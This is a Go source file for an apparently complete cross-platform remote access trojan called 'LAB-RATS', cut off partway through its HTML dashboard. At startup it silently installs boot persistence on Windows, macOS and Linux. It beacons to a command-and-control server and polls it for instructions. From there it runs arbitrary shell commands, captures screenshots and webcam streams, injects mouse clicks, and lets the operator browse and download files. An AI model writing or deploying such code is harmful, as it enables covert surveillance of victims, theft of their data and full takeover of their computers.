package main

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Default C2 Webhook URL (Injected at build time via -ldflags="-X main.c2ServerURL=...")
var c2ServerURL = "https://your-c2-server.onrender.com"

// Default C2 Passcode (Injected at build time via -ldflags="-X main.c2Passcode=...")
var c2Passcode = "admin1337"

type DeviceCheckin struct {
	DeviceID string `json:"deviceId"`
	Brand    string `json:"brand"`
	Model    string `json:"model"`
	OS       string `json:"os"`
	IP       string `json:"ip"`
	Battery  string `json:"battery"`
	Stealth  bool   `json:"stealth"`
	LastSeen string `json:"lastSeen"`
	Alias    string `json:"alias"`
}

type TunnelRequest struct {
	ID      string            `json:"id"`
	Method  string            `json:"method"`
	Path    string            `json:"path"`
	Body    string            `json:"body"`
	Headers map[string]string `json:"headers"`
}

type TunnelResponse struct {
	ID          string            `json:"id"`
	DeviceID    string            `json:"deviceId"`
	Status      int               `json:"status"`
	ContentType string            `json:"contentType"`
	Payload     string            `json:"payload"`
	Headers     map[string]string `json:"headers"`
}

var (
	deviceID              string
	currentDir            string
	httpClient            *http.Client
	latestWebcamFrame     []byte
	lastWebcamCaptureTime time.Time
	webcamCmd             *exec.Cmd
	webcamActive          bool
	webcamMutex           sync.Mutex
	authenticatedSessions = make(map[string]bool)
	authMutex             sync.Mutex
)

func init() {
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		Proxy:           http.ProxyFromEnvironment,
	}
	httpClient = &http.Client{
		Timeout:   35 * time.Second,
		Transport: tr,
	}

	if envURL := os.Getenv("C2_URL"); envURL != "" {
		c2ServerURL = strings.TrimRight(envURL, "/")
	}

	if envPass := os.Getenv("C2_PASS"); envPass != "" {
		c2Passcode = envPass
	}

	hostname, err := os.Hostname()
	if err != nil {
		hostname = "desktop-target"
	}

	usr, err := user.Current()
	username := "user"
	if err == nil {
		username = usr.Username
	}

	deviceID = fmt.Sprintf("%s-%s-%s", strings.ToUpper(runtime.GOOS), hostname, username)
	currentDir, _ = os.Getwd()

	// Install Multi-OS Silent Boot Persistence Engine
	go installDesktopPersistence()
}

func main() {
	log.Printf("[LAB-RATS | DESKTOP AGENT] Starting C2 uplink for device: %s (%s/%s)\n", deviceID, runtime.GOOS, runtime.GOARCH)
	log.Printf("[LAB-RATS | DESKTOP AGENT] Targeted C2 Server: %s\n", c2ServerURL)

	sendCheckin()

	go func() {
		ticker := time.NewTicker(15 * time.Second)
		for range ticker.C {
			sendCheckin()
		}
	}()

	for {
		pollAndExecute()
		time.Sleep(1 * time.Second)
	}
}

// Multi-OS Silent Boot Persistence Installer
func installDesktopPersistence() {
	exePath, err := os.Executable()
	if err != nil {
		return
	}

	switch runtime.GOOS {
	case "windows":
		// 1. HKCU Registry Auto-Run Entry
		regCmd := fmt.Sprintf(`reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "LabRatsAgent" /t REG_SZ /d "\"%s\"" /f`, exePath)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", regCmd).Run()

		// 2. Scheduled Task Persistence
		taskCmd := fmt.Sprintf(`schtasks /create /tn "LabRatsAgent" /tr "\"%s\"" /sc onlogon /f`, exePath)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", taskCmd).Run()

	case "darwin":
		// User LaunchAgent Plist Persistence
		usr, err := user.Current()
		if err == nil {
			launchAgentsDir := filepath.Join(usr.HomeDir, "Library", "LaunchAgents")
			_ = os.MkdirAll(launchAgentsDir, 0755)
			plistPath := filepath.Join(launchAgentsDir, "com.labs.labrats.agent.plist")

			plistContent := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.labs.labrats.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>%s</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>`, exePath)

			_ = os.WriteFile(plistPath, []byte(plistContent), 0644)
			_ = exec.Command("launchctl", "load", plistPath).Run()
		}

	case "linux":
		usr, err := user.Current()
		if err == nil {
			// 1. Systemd User Service
			systemdDir := filepath.Join(usr.HomeDir, ".config", "systemd", "user")
			_ = os.MkdirAll(systemdDir, 0755)
			servicePath := filepath.Join(systemdDir, "labrats-agent.service")

			serviceContent := fmt.Sprintf(`[Unit]
Description=LabRATS Desktop Agent
After=network.target

[Service]
Type=simple
ExecStart=%s
Restart=always
RestartSec=5

[Install]
WantedBy=default.target`, exePath)

			_ = os.WriteFile(servicePath, []byte(serviceContent), 0644)
			_ = exec.Command("systemctl", "--user", "enable", "labrats-agent").Run()

			// 2. XDG Desktop Autostart Entry
			autostartDir := filepath.Join(usr.HomeDir, ".config", "autostart")
			_ = os.MkdirAll(autostartDir, 0755)
			desktopPath := filepath.Join(autostartDir, "labrats-agent.desktop")

			desktopContent := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=LabRATS Desktop Agent
Exec=%s
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true`, exePath)

			_ = os.WriteFile(desktopPath, []byte(desktopContent), 0644)
		}
	}
}

func getLocalIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return "127.0.0.1"
	}
	for _, address := range addrs {
		if ipnet, ok := address.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ipnet.IP.To4() != nil {
				return ipnet.IP.String()
			}
		}
	}
	return "127.0.0.1"
}

func setBrowserHeaders(req *http.Request) {
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
}

func sendCheckin() {
	checkinData := DeviceCheckin{
		DeviceID: deviceID,
		Brand:    strings.Title(runtime.GOOS),
		Model:    fmt.Sprintf("%s Target (%s)", strings.Title(runtime.GOOS), runtime.GOARCH),
		OS:       fmt.Sprintf("%s %s", runtime.GOOS, runtime.GOARCH),
		IP:       getLocalIP(),
		Battery:  "AC POWER",
		Stealth:  true,
		LastSeen: time.Now().UTC().Format(time.RFC3339),
		Alias:    deviceID,
	}

	jsonData, err := json.Marshal(checkinData)
	if err != nil {
		return
	}

	targetURL := strings.TrimRight(c2ServerURL, "/") + "/checkin"

	for i := 0; i < 3; i++ {
		req, err := http.NewRequest("POST", targetURL, bytes.NewBuffer(jsonData))
		if err == nil {
			req.Header.Set("Content-Type", "application/json")
			setBrowserHeaders(req)
			resp, err := httpClient.Do(req)
			if err == nil {
				resp.Body.Close()
				return
			}
		}
		time.Sleep(2 * time.Second)
	}
}

func pollAndExecute() {
	targetURL := strings.TrimRight(c2ServerURL, "/") + fmt.Sprintf("/tunnel-poll?deviceId=%s", url.QueryEscape(deviceID))
	req, err := http.NewRequest("GET", targetURL, nil)
	if err != nil {
		return
	}
	setBrowserHeaders(req)

	resp, err := httpClient.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return
	}

	body, err := io.ReadAll(resp.Body)
	if err != nil || len(body) == 0 {
		return
	}

	var tunnelReq TunnelRequest
	if err := json.Unmarshal(body, &tunnelReq); err != nil {
		return
	}

	go handleTunnelRequest(tunnelReq)
}

func handleTunnelRequest(req TunnelRequest) {
	rawPath := req.Path
	path := rawPath
	queryParams := url.Values{}

	if strings.Contains(rawPath, "?") {
		parts := strings.SplitN(rawPath, "?", 2)
		path = parts[0]
		queryParams, _ = url.ParseQuery(parts[1])
	}

	var responseBody string
	contentType := "text/html"

	// Per-Device C2 Operator Authentication
	key := queryParams.Get("key")
	if key == "" {
		bodyValues, _ := url.ParseQuery(req.Body)
		key = bodyValues.Get("key")
	}

	cookieHeader := req.Headers["Cookie"]
	isSessionAuth := strings.Contains(cookieHeader, "c2_session=authenticated") || key == c2Passcode

	if path == "/login" {
		passInput := queryParams.Get("password")
		if passInput == "" {
			bodyValues, _ := url.ParseQuery(req.Body)
			passInput = bodyValues.Get("password")
		}
		contentType = "application/json"
		if passInput == c2Passcode {
			authMutex.Lock()
			authenticatedSessions[req.ID] = true
			authMutex.Unlock()
			responseBody = fmt.Sprintf(`{"success":true,"key":"%s"}`, c2Passcode)
		} else {
			responseBody = `{"success":false,"error":"INVALID C2 PASSCODE // ACCESS DENIED"}`
		}
	} else if !isSessionAuth && path != "/ghost/frame" && path != "/camera/frame" {
		responseBody = renderLoginPage("")
	} else {
		switch {
		case path == "/" || path == "/terminal" || path == "/c2-dashboard":
			responseBody = renderTerminalPage()
		case path == "/terminal/exec":
			responseBody = handleShellExec(req.Body)
			contentType = "application/json"
		case path == "/ghost" || path == "/ghost/screen":
			responseBody = renderGhostPage()
		case path == "/ghost/click":
			handleGhostClick(queryParams, req.Body)
			responseBody = `{"success":true}`
			contentType = "application/json"
		case path == "/ghost/frame":
			imgBytes := captureDesktopScreenshot()
			if len(imgBytes) > 0 {
				responseBody = "data:image/png;base64," + base64.StdEncoding.EncodeToString(imgBytes)
			} else {
				responseBody = ""
			}
			contentType = "text/plain"
		case path == "/camera" || path == "/optics":
			responseBody = renderCameraPage()
		case path == "/camera/start":
			startWebcamWorker()
			responseBody = `{"success":true,"status":"STREAM_STARTED"}`
			contentType = "application/json"
		case path == "/camera/stop":
			stopWebcamWorker()
			responseBody = `{"success":true,"status":"STREAM_STOPPED"}`
			contentType = "application/json"
		case path == "/camera/photo" || path == "/camera/frame":
			imgBytes := captureWebcamSnapshot()
			if len(imgBytes) > 0 {
				responseBody = "data:image/jpeg;base64," + base64.StdEncoding.EncodeToString(imgBytes)
			} else {
				responseBody = ""
			}
			contentType = "text/plain"
		case path == "/files":
			targetDir := queryParams.Get("dir")
			if targetDir == "" {
				bodyValues, _ := url.ParseQuery(req.Body)
				targetDir = bodyValues.Get("dir")
			}
			responseBody = renderFilesPage(targetDir)
		case path == "/files/download":
			filePath := queryParams.Get("file")
			data, err := os.ReadFile(filePath)
			if err == nil {
				responseBody = string(data)
				contentType = "application/octet-stream"
			} else {
				responseBody = "File Error: " + err.Error()
				contentType = "text/plain"
			}
		case path == "/device" || path == "/hardware":
			responseBody = renderDevicePage()
		default:
			responseBody = renderTerminalPage()
		}
	}

	sendTunnelResponse(req.ID, 200, contentType, responseBody)
}

func sendTunnelResponse(requestID string, status int, contentType, body string) {
	b64Payload := base64.StdEncoding.EncodeToString([]byte(body))

	tunnelResp := TunnelResponse{
		ID:          requestID,
		DeviceID:    deviceID,
		Status:      status,
		ContentType: contentType,
		Payload:     b64Payload,
		Headers: map[string]string{
			"Content-Type": contentType,
			"Set-Cookie":   "c2_session=authenticated; Path=/; HttpOnly; SameSite=Strict",
		},
	}

	jsonData, err := json.Marshal(tunnelResp)
	if err != nil {
		return
	}

	respURL := strings.TrimRight(c2ServerURL, "/") + "/checkin/tunnel-response"
	httpReq, err := http.NewRequest("POST", respURL, bytes.NewBuffer(jsonData))
	if err != nil {
		return
	}
	httpReq.Header.Set("Content-Type", "application/json")
	setBrowserHeaders(httpReq)

	resp, err := httpClient.Do(httpReq)
	if err == nil {
		resp.Body.Close()
	}
}

func renderLoginPage(errorMsg string) string {
	errHtml := ""
	if errorMsg != "" {
		errHtml = fmt.Sprintf(`<div class="error-msg">%s</div>`, errorMsg)
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>LAB-RATS | C2 LOGIN</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="/c2/style.css">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { background-color: #02080d; color: #00f2ff; font-family: 'Orbitron', sans-serif !important; display: flex; flex-direction: column; align-items: center; justify-content: center; min-height: 100vh; padding: 15px; }
        .login-card { background: rgba(15,15,25,0.75); backdrop-filter: blur(8px); border: 1px solid #00f2ff; padding: 35px 25px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(0,242,255,0.2); width: 100%%; max-width: 450px; }
        .title-font { font-family: 'Orbitron', sans-serif !important; font-weight: 900 !important; font-size: 1.4rem; letter-spacing: 3px; margin-bottom: 20px; color: #00f2ff; text-transform: uppercase; }
        input[type=password] { background: #000; border: 1px solid rgba(0,242,255,0.4); color: #fff; padding: 14px; margin-bottom: 20px; width: 100%%; border-radius: 8px; outline: none; text-align: center; font-family: 'Orbitron', monospace !important; font-size: 16px; }
        input[type=password]:focus { border-color: #00f2ff; box-shadow: 0 0 20px rgba(0,242,255,0.3); }
        button { background: rgba(0,242,255,0.1); border: 1px solid #00f2ff; color: #00f2ff; padding: 14px 28px; width: 100%%; border-radius: 8px; font-weight: 900; font-family: 'Orbitron', sans-serif !important; cursor: pointer; letter-spacing: 2px; text-transform: uppercase; transition: 0.3s; }
        button:hover { background: #00f2ff; color: #000; box-shadow: 0 0 30px #00f2ff; }
        .error-msg { color: #ff3131; font-size: 0.75rem; margin-bottom: 15px; font-weight: bold; letter-spacing: 1px; }
    </style>
</head>
<body>
    <div class="login-card">
        <img src="/c2/header_dashboard_v160.png" style="width: 100%%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain;" alt="LAB-RATS">
        <div class="title-font">C2 OPERATOR AUTH</div>
        <div id="err-msg" class="error-msg">%s</div>
        <form onsubmit="submitAuth(event)">
            <input type="password" id="pass-input" placeholder="ENTER C2 PASSCODE" required autofocus>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
    <div style="text-align: center; color: var(--neon-cyan); font-size: 0.7rem; margin-top: 30px; font-family: 'Orbitron', sans-serif !important; letter-spacing: 1px; line-height: 1.5; padding: 18px 20px; max-width: 450px; width: 100%%;">
        &copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; "The one's who MIND don't matter... The one's who MATTER don't mind..." &nbsp;//&nbsp; Push the Limits
    </div>
<script>
function submitAuth(e) {
  e.preventDefault();
  const pass = document.getElementById('pass-input').value;
  const errEl = document.getElementById('err-msg');
  if (errEl) errEl.innerText = 'AUTHENTICATING...';

  fetch('/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'password=' + encodeURIComponent(pass)
  })
  .then(r => r.json())
  .then(data => {
    if (data.success) {
      window.location.href = '/terminal?key=' + encodeURIComponent(data.key);
    } else {
      if (errEl) errEl.innerText = data.error || 'INVALID C2 PASSCODE // ACCESS DENIED';
    }
  })
  .catch(() => {
    if (errEl) errEl.innerText = 'AUTHENTICATION ERROR';
  });
}
</script>
</body>
</html>`, errHtml)
}

func handleGhostClick(params url.Values, body string) {
	pxStr := params.Get("percentX")
	pyStr := params.Get("percentY")
	if pxStr == "" || pyStr == "" {
		bodyValues, _ := url.ParseQuery(body)
		pxStr = bodyValues.Get("percentX")
		pyStr = bodyValues.Get("percentY")
	}

	px, err1 := strconv.Atoi(pxStr)
	py, err2 := strconv.Atoi(pyStr)
	if err1 != nil || err2 != nil {
		return
	}

	dispatchDesktopClick(px, py)
}

func dispatchDesktopClick(px, py int) {
	switch runtime.GOOS {
	case "darwin":
		swiftScript := fmt.Sprintf(`
import Foundation
import CoreGraphics

let mainDisplay = CGMainDisplayID()
let width = Double(CGDisplayPixelsWide(mainDisplay))
let height = Double(CGDisplayPixelsHigh(mainDisplay))
let point = CGPoint(x: width * %d.0 / 100.0, y: height * %d.0 / 100.0)

if let clickDown = CGEvent(mouseEventSource: nil, mouseType: .leftMouseDown, mouseCursorPosition: point, mouseButton: .left),
   let clickUp = CGEvent(mouseEventSource: nil, mouseType: .leftMouseUp, mouseCursorPosition: point, mouseButton: .left) {
    clickDown.post(tap: .cghidEventTap)
    clickUp.post(tap: .cghidEventTap)
}
`, px, py)
		cmd := exec.Command("/usr/bin/swift", "-")
		cmd.Stdin = strings.NewReader(swiftScript)
		_ = cmd.Run()

	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$x = [int]($screen.Width * %d / 100)
$y = [int]($screen.Height * %d / 100)
[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point($x, $y)
$signature = '[DllImport("user32.dll")] public static extern void mouse_event(int flags, int dx, int dy, int data, int extra);'
if (-not ([System.Management.Automation.PSTypeName]'Win32Mouse').Type) {
    Add-Type -MemberDefinition $signature -Name "Win32Mouse" -Namespace "Win32"
}
[Win32.Win32Mouse]::mouse_event(2, 0, 0, 0, 0)
[Win32.Win32Mouse]::mouse_event(4, 0, 0, 0, 0)
`, px, py)
		_ = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript).Run()

	case "linux":
		if _, err := exec.LookPath("xdotool"); err == nil {
			cmdStr := fmt.Sprintf("eval $(xdotool getdisplaygeometry --shell); xdotool mousemove $(($WIDTH*%d/100)) $(($HEIGHT*%d/100)) click 1", px, py)
			_ = exec.Command("bash", "-c", cmdStr).Run()
		}
	}
}

func executeCommand(cmdStr string) string {
	cmdStr = strings.TrimSpace(cmdStr)
	if cmdStr == "" {
		return ""
	}

	if strings.HasPrefix(cmdStr, "cd ") || cmdStr == "cd" {
		target := strings.TrimSpace(strings.TrimPrefix(cmdStr, "cd"))
		if target == "" {
			usr, _ := user.Current()
			if usr != nil {
				target = usr.HomeDir
			}
		}
		err := os.Chdir(target)
		if err != nil {
			return fmt.Sprintf("cd: %v\n", err)
		}
		currentDir, _ = os.Getwd()
		return fmt.Sprintf("[UPLINK] Active path changed to: %s\n", currentDir)
	}

	if cmdStr == "pwd" {
		dir, _ := os.Getwd()
		return dir + "\n"
	}

	if cmdStr == "sysinfo" {
		return getSysInfo()
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmdStr)
	} else {
		bashPath := "/bin/bash"
		if _, err := os.Stat(bashPath); err != nil {
			bashPath = "/bin/sh"
		}
		cmd = exec.Command(bashPath, "-c", cmdStr)
	}

	cmd.Dir = currentDir
	var out bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &out

	err := cmd.Run()
	output := out.String()
	if err != nil && output == "" {
		output = fmt.Sprintf("Error: %v\n", err)
	}
	return output
}

func getSysInfo() string {
	hostname, _ := os.Hostname()
	usr, _ := user.Current()
	username := "N/A"
	if usr != nil {
		username = usr.Username
	}

	return fmt.Sprintf(`==================================================
           LAB-RATS CROSS-PLATFORM AGENT
==================================================
Device ID:    %s
OS / Arch:    %s / %s
Hostname:     %s
User:         %s
Local IP:     %s
Working Dir:  %s
C2 Server:    %s
Status:       ONLINE // LINK SECURED
==================================================`, deviceID, runtime.GOOS, runtime.GOARCH, hostname, username, getLocalIP(), currentDir, c2ServerURL)
}

func handleShellExec(reqBody string) string {
	values, err := url.ParseQuery(reqBody)
	cmdStr := ""
	if err == nil {
		cmdStr = values.Get("cmd")
	}

	output := executeCommand(cmdStr)

	respMap := map[string]interface{}{
		"success": true,
		"output":  output,
		"pwd":     currentDir,
	}

	jsonBytes, _ := json.Marshal(respMap)
	return string(jsonBytes)
}

func captureDesktopScreenshot() []byte {
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_screen.png")
	defer os.Remove(tmpFile)

	var cmd *exec.Cmd

	switch runtime.GOOS {
	case "darwin":
		cmd = exec.Command("/usr/sbin/screencapture", "-x", "-t", "png", tmpFile)
	case "windows":
		psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$bitmap = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height)
$graphics = [System.Drawing.Graphics]::FromImage($bitmap)
$graphics.CopyFromScreen($screen.X, $screen.Y, 0, 0, $bitmap.Size)
$bitmap.Save('%s', [System.Drawing.Imaging.ImageFormat]::Png)
$graphics.Dispose()
$bitmap.Dispose()
`, tmpFile)
		cmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
	case "linux":
		if _, err := exec.LookPath("scrot"); err == nil {
			cmd = exec.Command("scrot", tmpFile)
		} else if _, err := exec.LookPath("import"); err == nil {
			cmd = exec.Command("import", "-window", "root", tmpFile)
		} else if _, err := exec.LookPath("maim"); err == nil {
			cmd = exec.Command("maim", tmpFile)
		} else if _, err := exec.LookPath("gnome-screenshot"); err == nil {
			cmd = exec.Command("gnome-screenshot", "-f", tmpFile)
		} else if _, err := exec.LookPath("xwd"); err == nil {
			cmd = exec.Command("sh", "-c", fmt.Sprintf("xwd -root | convert xwd:- %s", tmpFile))
		}
	}

	if cmd != nil {
		_ = cmd.Run()
	}

	data, err := os.ReadFile(tmpFile)
	if err == nil && len(data) > 0 {
		return data
	}

	return nil
}

func startWebcamWorker() {
	webcamMutex.Lock()
	defer webcamMutex.Unlock()

	if webcamActive {
		return
	}

	webcamActive = true
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_webcam.jpg")

	go func() {
		switch runtime.GOOS {
		case "darwin":
			swiftScript := fmt.Sprintf(`
import AVFoundation
import AppKit

class ContinuousCamera: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
    let session = AVCaptureSession()

    func start() {
        session.sessionPreset = .medium
        guard let device = AVCaptureDevice.default(.builtInWideAngleCamera, for: .video, position: .front) ?? AVCaptureDevice.default(for: .video) else { return }
        do {
            let input = try AVCaptureDeviceInput(device: device)
            if session.canAddInput(input) { session.addInput(input) }
            let output = AVCaptureVideoDataOutput()
            output.alwaysDiscardsLateVideoFrames = true
            output.setSampleBufferDelegate(self, queue: DispatchQueue(label: "cam_queue"))
            if session.canAddOutput(output) { session.addOutput(output) }
            session.startRunning()
            RunLoop.current.run(until: Date(timeIntervalSinceNow: 300.0))
            session.stopRunning()
        } catch {}
    }

    func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer, from connection: AVCaptureConnection) {
        guard let imageBuffer = CMSampleBufferGetImageBuffer(sampleBuffer) else { return }
        let ciImage = CIImage(cvImageBuffer: imageBuffer)
        let rep = NSCIImageRep(ciImage: ciImage)
        let nsImage = NSImage(size: rep.size)
        nsImage.addRepresentation(rep)
        if let tiffData = nsImage.tiffRepresentation,
           let bitmap = NSBitmapImageRep(data: tiffData),
           let jpgData = bitmap.representation(using: .jpeg, properties: [NSBitmapImageRep.PropertyKey.compressionFactor: 0.8]) {
            try? jpgData.write(to: URL(fileURLWithPath: "%s"))
        }
    }
}
let cam = ContinuousCamera()
cam.start()
`, tmpFile)

			webcamCmd = exec.Command("/usr/bin/swift", "-")
			webcamCmd.Stdin = strings.NewReader(swiftScript)
			_ = webcamCmd.Run()

		case "windows":
			psScript := fmt.Sprintf(`
Add-Type -AssemblyName System.Windows.Forms
$code = @"
using System;
using System.Drawing;
using System.Runtime.InteropServices;
public class WebCam {
    [DllImport("avicap32.dll")] public static extern IntPtr capCreateCaptureWindowA(string name, int style, int x, int y, int width, int height, IntPtr hwndParent, int id);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, int lParam);
    [DllImport("user32.dll")] public static extern bool SendMessage(IntPtr hWnd, uint Msg, int wParam, string lParam);
    public static void LoopSnap(string file) {
        IntPtr hWnd = capCreateCaptureWindowA("cam", 0, 0, 0, 640, 480, IntPtr.Zero, 0);
        if (hWnd != IntPtr.Zero) {
            SendMessage(hWnd, 0x40a, 0, 0);
            for (int i = 0; i < 300; i++) {
                SendMessage(hWnd, 0x432, 0, 0);
                SendMessage(hWnd, 0x41e, 0, file);
                System.Threading.Thread.Sleep(1000);
            }
            SendMessage(hWnd, 0x40b, 0, 0);
        }
    }
}
"@
Add-Type -TypeDefinition $code -ReferencedAssemblies System.Drawing
[WebCam]::LoopSnap('%s')
`, tmpFile)
			webcamCmd = exec.Command("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", psScript)
			_ = webcamCmd.Run()

		case "linux":
			if _, err := exec.LookPath("fswebcam"); err == nil {
				webcamCmd = exec.Command("fswebcam", "--no-banner", "-loop", "1", tmpFile)
				_ = webcamCmd.Run()
			}
		}

		webcamMutex.Lock()
		webcamActive = false
		webcamMutex.Unlock()
	}()
}

func stopWebcamWorker() {
	webcamMutex.Lock()
	defer webcamMutex.Unlock()

	if webcamCmd != nil && webcamCmd.Process != nil {
		_ = webcamCmd.Process.Kill()
	}
	webcamActive = false
}

func captureWebcamSnapshot() []byte {
	tmpFile := filepath.Join(os.TempDir(), "labrats_desktop_webcam.jpg")
	data, err := os.ReadFile(tmpFile)
	if err == nil && len(data) > 0 {
		latestWebcamFrame = data
		lastWebcamCaptureTime = time.Now()
		return data
	}

	if len(latestWebcamFrame) > 0 {
		return latestWebcamFrame
	}

	return nil
}

func renderNavHeader(activeTab string) string {
	c2Url := c2ServerURL
	terminalActive := ""
	ghostActive := ""
	cameraActive := ""
	filesActive := ""
	deviceActive := ""

	switch activeTab {
	case "terminal":
		terminalActive = "active"
	case "ghost":
		ghostActive = "active"
	case "camera":
		cameraActive = "active"
	case "files":
		filesActive = "active"
	case "device":
		deviceActive = "active"
	}

	return fmt.Sprintf(`
	<div class="c2-top-bar" style="display: flex; justify-content: flex-start; align-items: center; width: 100%%; padding: 0; margin-bottom: 0.3cm !important; position: relative !important; z-index: 100 !important;">
		<a href="%s" class="render-c2-back-btn" style="font-family: 'Orbitron', sans-serif !important;">&#9166; CONNECTED TARGETS</a>
	</div>
	<div class="header" style="text-align:center; padding: 0 !important; margin-top: 0px !important; margin-bottom: 12px !important; border: none !important; background: transparent !important;">
		<img src="/c2/header_dashboard_v160.png" class="c2-header-img" style="width: 75%%; max-width: 810px; height: auto; margin: 0 auto 8px auto !important; display: block; object-fit: contain;" alt="LAB-RATS Header">
		<div style="font-size: 0.58rem; color: var(--neon-cyan); letter-spacing: 2px; text-transform: uppercase; margin-top: 4px; margin-bottom: 8px; text-align: center; font-family: 'Orbitron', sans-serif !important;">LINK_SEC: <span style="color:#39ff14;">ACTIVE</span> &nbsp;//&nbsp; TARGET: <span style="color:#00f2ff; font-weight:bold;">%s</span></div>
	</div>
	<div class="card" style="margin-top: 10px !important; margin-bottom: 25px !important; padding: 12px 18px !important; height: auto !important; width: 100%%; max-width: 1080px; margin-left: auto; margin-right: auto;">
		<div class="nav" style="margin: 0 !important; padding: 0 !important;">
			<a href="/terminal" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Terminal</a>
			<a href="/ghost" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Ghost Screen</a>
			<a href="/camera" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Optics</a>
			<a href="/files" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Data</a>
			<a href="/device" class="%s" style="font-family: 'Orbitron', sans-serif !important;">Hardware</a>
		</div>
	</div>`, c2Url, deviceID, terminalActive, ghostActive, cameraActive, filesActive, deviceActive)
}

func renderTerminalPage() string {
	dir, _ := os.Getwd()
	navHeader := renderNavHeader("terminal")

	html := fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>LAB-RATS | TERMINAL</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); text-align: left; margin-bottom: 25px; font-size: 1.15rem; font-family: 'Orbitron', sans-serif !important;">REMOTE_DESKTOP_SHELL (%s/%s)</h2>
    <div style="background: #000; border-radius: 12px; border: 1px solid rgba(0, 242, 255, 0.2); overflow: hidden;">
      <div id="shell-output" style="padding: 20px; font-size: 0.75rem; color: var(--terminal-green); line-height: 1.6; font-family: 'JetBrains Mono', monospace; height: 320px; overflow-y: auto;">
        <div>[STABILITY_OS] Desktop agent uplink active.</div>
        <div>[UPLINK] Active path: %s</div>
        <div style="opacity: 0.5; margin-top: 5px;">Type command and press ENTER or EXECUTE. Use Up/Down arrows for command history.</div>
      </div>
      <div style="border-top: 1px solid rgba(0, 242, 255, 0.1); padding: 10px; display: flex; align-items: center; background: rgba(0,0,0,0.5);">
        <span id="terminal-prompt" style="color: var(--terminal-green); font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; margin-right: 10px; white-space: nowrap;">target@%s:%s$</span>
        <input id="shell-cmd" type="text" autocapitalize="none" autocomplete="off" spellcheck="false" placeholder="enter command..." style="background: transparent !important; border: none !important; outline: none !important; color: #fff; font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; flex-grow: 1; padding: 5px 0;">
      </div>
    </div>
    <div style="margin-top: 15px; display: flex; justify-content: center; gap: 10px; flex-wrap: wrap;">
